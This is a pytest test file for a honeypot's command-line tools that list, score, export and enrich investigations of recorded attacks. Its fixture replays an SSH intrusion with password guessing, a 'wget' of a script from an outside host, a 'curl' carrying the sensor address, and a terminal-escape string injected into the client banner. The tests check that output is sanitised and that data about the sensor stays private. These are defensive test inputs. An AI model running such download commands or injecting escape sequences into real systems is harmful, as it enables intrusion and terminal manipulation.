"""The ``investigations`` and ``intelligence`` commands on a recorded attack."""

import json
import re
import socket
from pathlib import Path
from typing import Any

import pytest

from honeypot.cli import EXIT_FAILURE, EXIT_OK, EXIT_USAGE, main
from honeypot.storage.sqlite import SqliteStore
from tests.activity import SENSOR, Recorded, events_of
from tests.intelligence import Reply, Request, fake_service

SHA = "f" * 64
SOURCE = "45.0.0.9"
HOSTILE = "\x1b]0;owned\x07\u202e"


@pytest.fixture
def attack(tmp_path: Path) -> Recorded:
    session = Recorded(source=SOURCE).client(f"SSH-2.0-{HOSTILE}")
    for number in range(5):
        session.login("root", f"guess{number}")
    session.login("root", "root", accepted=True)
    session.command(f"wget http://45.0.0.1/x.sh {HOSTILE}", "download")
    session.command(f"curl http://45.0.0.1/?from={SENSOR}", "download")
    session.upload(SHA).sample(SHA, "malicious")
    again = Recorded(source=SOURCE, after=60).client(f"SSH-2.0-{HOSTILE}")
    quiet = Recorded("http", source="198.51.100.9", after=500)
    store = SqliteStore(tmp_path / "honeypot.db")
    store.open_for_writing()
    store.write_events(events_of(session.end(), again.end(), quiet.end()))
    store.close()
    return session


def _config(folder: Path, *providers: dict[str, Any], **settings: Any) -> str:
    path = folder / "honeypot.yaml"
    path.write_text(
        json.dumps(
            {
                "telemetry": {"sinks": [{"type": "sqlite", "path": "honeypot.db"}]},
                "canary_tokens": [{"name": "planted", "value": "PLANTED-TOKEN"}],
                "threat_intelligence": {"providers": list(providers), **settings},
            }
        )
    )
    return str(path)


def _run(capsys: pytest.CaptureFixture[str], *arguments: str) -> str:
    assert main(list(arguments)) == EXIT_OK
    output = capsys.readouterr().out
    assert not re.search(r"[\x1b\x07\u202e]", output)
    return output


@pytest.fixture
def database(tmp_path: Path, attack: Recorded) -> list[str]:
    return ["--database", str(tmp_path / "honeypot.db")]


def test_list(capsys: pytest.CaptureFixture[str], database: list[str], attack: Recorded) -> None:
    lines = _run(capsys, "investigations", "list", *database).splitlines()
    assert lines[0].split()[:3] == ["ID", "SCORE", "PRIORITY"]
    assert lines[1].startswith(attack.id[:8])
    assert SOURCE in lines[1]
    assert len(lines) == 3


@pytest.mark.parametrize(
    ("filters", "count"),
    [
        (["--min-score", "1"], 1),
        (["--source-ip", SOURCE], 1),
        (["--source-ip", "9.9.9.9"], 0),
        (["--technique", "t1110.001"], 1),
        (["--technique", "T1486"], 0),
        (["--limit", "1"], 1),
        (["--since", "1m"], 0),
        (["--since", "all"], 2),
        (["--since", "3h"], 2),
    ],
)
def test_list_filters(
    capsys: pytest.CaptureFixture[str], database: list[str], filters: list[str], count: int
) -> None:
    output = _run(capsys, "investigations", "list", *database, "--json", *filters)
    assert len([json.loads(line) for line in output.splitlines()]) == count


def test_show(capsys: pytest.CaptureFixture[str], database: list[str], attack: Recorded) -> None:
    output = _run(capsys, "investigations", "show", attack.id[:8], *database)
    for text in (
        f"id:          {attack.id}",
        "sessions:    2, linked with medium confidence",
        "6 logins with 1 user name and 6 passwords",
        "T1110.001  Credential Access: Brute Force: Password Guessing (observed, medium",
        "ssh: 6 login attempts, accepted; delivery of files or malware",
        "both used the client",
        f"{SHA}  malicious",
        "url     http://45.0.0.1/x.sh",
    ):
        assert text in output
    record = json.loads(_run(capsys, "investigations", "show", attack.id, *database, "--json"))
    assert record["id"] == attack.id
    assert "threat_intelligence" not in record


def test_an_investigation_is_found_by_any_of_its_sessions(
    capsys: pytest.CaptureFixture[str], database: list[str], attack: Recorded
) -> None:
    record = json.loads(_run(capsys, "investigations", "show", attack.id, *database, "--json"))
    other = record["sessions"][1]["session_id"]
    assert f"id:          {attack.id}" in _run(capsys, "investigations", "show", other, *database)


def test_wrong_ids(capsys: pytest.CaptureFixture[str], database: list[str]) -> None:
    assert main(["investigations", "show", "nothing", *database]) == EXIT_FAILURE
    assert "no investigation nothing in this period" in capsys.readouterr().err
    assert main(["investigations", "show", "", *database]) == EXIT_FAILURE
    assert "ambiguous" in capsys.readouterr().err


@pytest.mark.parametrize("since", ["1w", "0h", "-1h", "h", "1 h", "9999999d"])
def test_wrong_periods(since: str) -> None:
    with pytest.raises(SystemExit) as caught:
        main(["investigations", "list", "--since", since])
    assert caught.value.code == EXIT_USAGE


def test_weights_come_from_the_configuration(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, attack: Recorded
) -> None:
    path = tmp_path / "weights.yaml"
    path.write_text(
        "telemetry: {sinks: [{type: sqlite, path: honeypot.db}]}\n"
        "investigations: {weights: {malware-delivery: 1, password-guessing: 0}}\n"
    )
    output = _run(capsys, "investigations", "show", attack.id, "-c", str(path), "--json")
    factors = {item["name"]: item["points"] for item in json.loads(output)["score"]["factors"]}
    assert factors["malware-delivery"] == 1
    assert "password-guessing" not in factors


def test_export(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, database: list[str], attack: Recorded
) -> None:
    target = tmp_path / "bundle.json"
    command = ["investigations", "export", attack.id, str(target), *database]
    output = _run(capsys, *command, "--tlp", "green")
    assert (
        f"left out http://45.0.0.1/?from={SENSOR}: it contains an address of this sensor" in output
    )
    assert target.stat().st_mode & 0o777 == 0o600
    text = target.read_text()
    assert json.loads(text)["type"] == "bundle"
    assert SENSOR not in text
    assert main(command) == EXIT_FAILURE
    assert "exists already" in capsys.readouterr().err


# Threat intelligence

KEY = {"api_key_env": "SERVICE_KEY"}


def _answer(request: Request) -> Reply:
    if request.path.startswith("/files/"):
        return Reply({"data": {"attributes": {"last_analysis_stats": {"malicious": 9}}}})
    if request.path == "/check":
        return Reply({"data": {"abuseConfidenceScore": 80, "totalReports": 3}})
    return Reply({}, 500)


@pytest.fixture(autouse=True)
def key(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("SERVICE_KEY", "not-a-real-key")


def test_services_are_asked_once(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, attack: Recorded
) -> None:
    with fake_service(_answer) as service:
        config = _config(
            tmp_path,
            {"type": "virustotal", "share": ["sha256", "url"], "url": service.url, **KEY},
            {"type": "abuseipdb", "share": ["ip"], "url": service.url, **KEY},
        )
        show = ["investigations", "show", attack.id, "-c", config]
        assert "what services say" not in _run(capsys, *show)
        assert service.requests == []

        first = _run(capsys, *show, "--enrich")
        paths = sorted(request.path.split("/")[1] for request in service.requests)
        # The file, the harmless URL, and the two addresses.
        assert paths == ["check", "check", "files", "urls"]
        assert f"{SHA}  virustotal: malicious, 9 of 9 engines call it malicious" in first
        assert f"{SOURCE}  abuseipdb: malicious, abuse confidence 80%" in first
        assert "was not sent to any service: it contains an address of this sensor" in first
        assert "virustotal: http://45.0.0.1/x.sh not looked up, the service answered" in first
        assert SENSOR not in str(service.requests)

        service.requests.clear()
        _run(capsys, *show, "--enrich")
        # Only what failed is asked again.
        assert [request.path.split("/")[1] for request in service.requests] == ["urls"]

        service.requests.clear()
        assert "9 of 9 engines" in _run(capsys, *show)
        assert service.requests == []


def test_a_limit_is_kept_across_runs(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, attack: Recorded
) -> None:
    with fake_service(_answer) as service:
        limits = {"per_day": 1}
        config = _config(
            tmp_path,
            {"type": "abuseipdb", "share": ["ip"], "url": service.url, "limits": limits, **KEY},
        )
        for _ in range(2):
            output = _run(capsys, "investigations", "show", attack.id, "-c", config, "--enrich")
            assert "abuseipdb: 1 indicator(s) not looked up, the limit of 1 requests per" in output
        assert len(service.requests) == 1


def test_a_service_that_asks_for_a_pause_gets_it(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, attack: Recorded
) -> None:
    with fake_service(lambda r: Reply({}, 429, {"Retry-After": "3600"})) as service:
        config = _config(
            tmp_path, {"type": "abuseipdb", "share": ["ip"], "url": service.url, **KEY}
        )
        show = ["investigations", "show", attack.id, "-c", config, "--enrich"]
        assert "2 indicator(s) not looked up, the service asked for a pause" in _run(capsys, *show)
        assert "try again in 1 hour" in _run(capsys, *show)
        assert len(service.requests) == 1


def test_enriching_needs_services(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, database: list[str], attack: Recorded
) -> None:
    show = ["investigations", "show", attack.id, "--enrich"]
    assert main([*show, *database]) == EXIT_USAGE
    assert main([*show, "-c", _config(tmp_path)]) == EXIT_USAGE
    assert "lists no threat intelligence providers" in capsys.readouterr().err


def _collection(*addresses: str) -> dict[str, Any]:
    pattern = " OR ".join(f"ipv4-addr:value = '{address}'" for address in addresses)
    return {"objects": [{"type": "indicator", "name": f"Bot {HOSTILE}", "pattern": f"[{pattern}]"}]}


def test_feeds_are_downloaded_and_compared_here(
    capsys: pytest.CaptureFixture[str], tmp_path: Path, attack: Recorded
) -> None:
    with fake_service(lambda request: Reply(_collection(SOURCE, "9.9.9.9"))) as service:
        config = _config(tmp_path, {"type": "taxii", "name": "shared", "url": service.url})
        output = _run(capsys, "intelligence", "update", "-c", config)
        assert output == "shared: 2 indicators received, 0 entries not usable, 2 kept\n"
        service.requests.clear()

        output = _run(capsys, "investigations", "show", attack.id, "-c", config)
        assert f"listed in feeds:\n  {SOURCE}  shared: Bot" in output
        output = _run(capsys, "intelligence", "lookup", "9.9.9.9", "-c", config)
        assert "shared: listed as Bot" in output
        assert "nothing known" in _run(
            capsys, "intelligence", "lookup", "a.example", "-c", config, "--offline"
        )
        rows = _run(capsys, "intelligence", "status", "-c", config).splitlines()
        assert rows[1].split()[:6] == ["shared", "taxii", "yes", "nothing", "1", "2"]
        assert service.requests == []


def test_a_failed_download_is_reported_and_starts_again(
    capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    replies = [
        Reply({**_collection("9.9.9.1"), "more": True, "next": "2"}),
        Reply({}, 500),
        Reply(_collection("9.9.9.1")),
    ]
    with fake_service(lambda request: replies.pop(0)) as service:
        config = _config(tmp_path, {"type": "taxii", "url": service.url})
        assert main(["intelligence", "update", "-c", config]) == EXIT_FAILURE
        assert "taxii: failed, the service answered with an error" in capsys.readouterr().out
        _run(capsys, "intelligence", "update", "-c", config)
        starts = [request.query["added_after"][:16] for request in service.requests]
        assert "next" not in service.requests[2].query
        assert len(starts) == 3


def test_a_feed_stops_at_its_limits(capsys: pytest.CaptureFixture[str], tmp_path: Path) -> None:
    def endless(request: Request) -> Reply:
        return Reply({**_collection("9.9.9.1", "9.9.9.2"), "more": True, "next": "x"})

    with fake_service(endless) as service:
        taxii = {"type": "taxii", "url": service.url}
        config = _config(tmp_path, {**taxii, "max_indicators": 1})
        output = _run(capsys, "intelligence", "update", "-c", config)
        assert "1 kept; stopped at max_indicators" in output
        config = _config(tmp_path, {**taxii, "name": "b", "limits": {"per_day": 3}})
        service.requests.clear()
        assert main(["intelligence", "update", "-c", config]) == EXIT_FAILURE
        assert "the limit of 3 requests per day is reached" in capsys.readouterr().out
        assert len(service.requests) == 3


def test_wrong_intelligence_commands(capsys: pytest.CaptureFixture[str], tmp_path: Path) -> None:
    config = _config(tmp_path)
    assert main(["intelligence", "status", "-c", config]) == EXIT_USAGE
    config = _config(tmp_path, {"type": "greynoise", "share": ["ip"], **KEY})
    assert main(["intelligence", "update", "-c", config]) == EXIT_USAGE
    assert main(["intelligence", "update", "other", "-c", config]) == EXIT_USAGE
    assert main(["intelligence", "lookup", "not an indicator", "-c", config]) == EXIT_FAILURE
    capsys.readouterr()


def test_what_the_policy_withholds_is_not_looked_up(
    capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    with fake_service(_answer) as service:
        config = _config(
            tmp_path,
            {"type": "virustotal", "share": ["url", "domain", "ip"], "url": service.url, **KEY},
            withhold=["my-company.com"],
        )
        for value in ("http://45.0.0.1/?t=planted-token", "vpn.my-company.com", "10.1.1.1"):
            output = _run(capsys, "intelligence", "lookup", value, "-c", config)
            assert "was not sent to any service" in output
        assert "no service may be sent" in _run(capsys, "intelligence", "lookup", SHA, "-c", config)
        assert service.requests == []


def test_analysis_sends_nothing(
    capsys: pytest.CaptureFixture[str],
    tmp_path: Path,
    attack: Recorded,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def refuse(*arguments: Any, **options: Any) -> Any:
        raise AssertionError("the analysis tried to use the network")

    monkeypatch.setattr(socket, "getaddrinfo", refuse)
    monkeypatch.setattr(socket.socket, "connect", refuse)
    config = _config(tmp_path, {"type": "virustotal", "share": ["ip", "sha256", "url"], **KEY})
    _run(capsys, "investigations", "list", "-c", config)
    _run(capsys, "investigations", "show", attack.id, "-c", config)
    _run(capsys, "investigations", "export", attack.id, str(tmp_path / "b.json"), "-c", config)
    _run(capsys, "intelligence", "lookup", SOURCE, "--offline", "-c", config)
    _run(capsys, "intelligence", "status", "-c", config)
